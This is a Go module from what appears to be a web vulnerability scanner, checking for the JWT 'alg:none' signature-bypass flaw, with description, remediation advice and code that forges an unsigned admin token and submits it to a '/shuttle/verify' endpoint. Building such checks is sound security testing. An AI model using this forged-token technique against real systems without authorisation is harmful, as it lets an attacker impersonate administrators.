package semiautomated

import (
	"encoding/base64"
	"fmt"
	"io"
	"net/url"
	"strconv"
	"strings"
	"time"

	"github.com/jshultz00/omniscan/internal/scanner"
)

func init() { scanner.Register(&jwtModule{}) }

type jwtModule struct{}

func (m *jwtModule) ID() string { return "CWE-347" }
func (m *jwtModule) Name() string {
	return "Improper Verification of Cryptographic Signature (JWT alg:none)"
}
func (m *jwtModule) OWASP() string              { return "A02 Cryptographic Failures" }
func (m *jwtModule) Tier() scanner.Tier         { return scanner.TierSemiAutomated }
func (m *jwtModule) Severity() scanner.Severity { return scanner.SeverityCritical }
func (m *jwtModule) Description() string {
	return "Some JWT libraries respect the algorithm field in the token header and will accept tokens with alg:none, meaning no signature is required. An attacker can craft an arbitrary token with any claims (including admin:true) and the server will accept it as valid."
}
func (m *jwtModule) Exploitation() string {
	return "Obtain any valid JWT. Decode the header, change alg to \"none\", encode new claims (e.g. admin:true), concatenate header.claims. (empty signature). Submit the forged token to a JWT-protected endpoint. If the server accepts it, any attacker can impersonate any user including administrators."
}
func (m *jwtModule) Remediation() string {
	return "Reject tokens where the alg field is \"none\". Explicitly specify the expected algorithm when verifying tokens — never trust the algorithm field from the token itself. Use a mature JWT library that is not vulnerable to the alg:none attack (CVE-2015-9235 and related)."
}

func (m *jwtModule) Run(ctx *scanner.Context) (*scanner.Finding, error) {
	// Step 1: GET /shuttle to see what kind of JWT the page uses
	resp, err := ctx.Client.Get(ctx.Target + "/shuttle")
	if err != nil {
		return &scanner.Finding{Status: scanner.StatusNotDetected, Evidence: []scanner.Evidence{{Note: "GET /shuttle failed: " + err.Error()}}}, nil
	}
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 32*1024))
	resp.Body.Close()

	// Step 2: Craft alg:none token
	headerJSON := `{"alg":"none","typ":"JWT"}`
	now := time.Now().Unix()
	claimsJSON := fmt.Sprintf(`{"sub":"command","admin":true,"role":"station_command","iat":%s,"exp":%s}`,
		strconv.FormatInt(now, 10),
		strconv.FormatInt(now+3600, 10))

	header := base64.RawURLEncoding.EncodeToString([]byte(headerJSON))
	claims := base64.RawURLEncoding.EncodeToString([]byte(claimsJSON))
	forgedToken := header + "." + claims + "."

	// Step 3: Submit to /shuttle/verify
	resp2, err := ctx.Client.PostForm(ctx.Target+"/shuttle/verify", url.Values{"token": {forgedToken}})
	if err != nil {
		return &scanner.Finding{Status: scanner.StatusNotDetected, Evidence: []scanner.Evidence{{Note: "POST /shuttle/verify failed: " + err.Error()}}}, nil
	}
	body2, _ := io.ReadAll(io.LimitReader(resp2.Body, 32*1024))
	resp2.Body.Close()

	bodyStr2 := string(body2)
	pageBody := string(body)

	var note strings.Builder
	note.WriteString("Forged alg:none JWT submitted to /shuttle/verify.\n\n")
	note.WriteString("Token: " + forgedToken + "\n\n")
	note.WriteString("Claims: " + claimsJSON + "\n\n")

	autoHit := strings.Contains(strings.ToLower(bodyStr2), "verified") ||
		strings.Contains(strings.ToLower(bodyStr2), "welcome") ||
		strings.Contains(strings.ToLower(bodyStr2), "command") ||
		strings.Contains(strings.ToLower(bodyStr2), "admin") ||
		strings.Contains(strings.ToLower(bodyStr2), "pass")

	if autoHit {
		note.WriteString("AUTOMATIC DETECTION: Response contains acceptance indicators (verified/admin/welcome).")
	} else {
		note.WriteString("Manual review: inspect the response below to determine if the unsigned token was accepted.")
	}

	return &scanner.Finding{
		Status: scanner.StatusNeedsReview,
		Evidence: []scanner.Evidence{
			{
				Label:    "GET /shuttle — original page",
				Request:  "GET " + ctx.Target + "/shuttle",
				Response: fmt.Sprintf("HTTP %d — %d bytes\n\n%s", resp.StatusCode, len(pageBody), truncate(pageBody, 600)),
			},
			{
				Label:    "POST /shuttle/verify with forged alg:none token",
				Request:  fmt.Sprintf("POST %s/shuttle/verify\ntoken=%s", ctx.Target, forgedToken),
				Response: fmt.Sprintf("HTTP %d — %d bytes\n\n%s", resp2.StatusCode, len(body2), truncate(bodyStr2, 1000)),
				Note:     note.String(),
			},
		},
		ConfirmationPrompt: "Does the response above indicate the server accepted the unsigned alg:none JWT (e.g., shows 'verified', displays admin claims, or does not return an error)?",
	}, nil
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "\n... [truncated]"
}
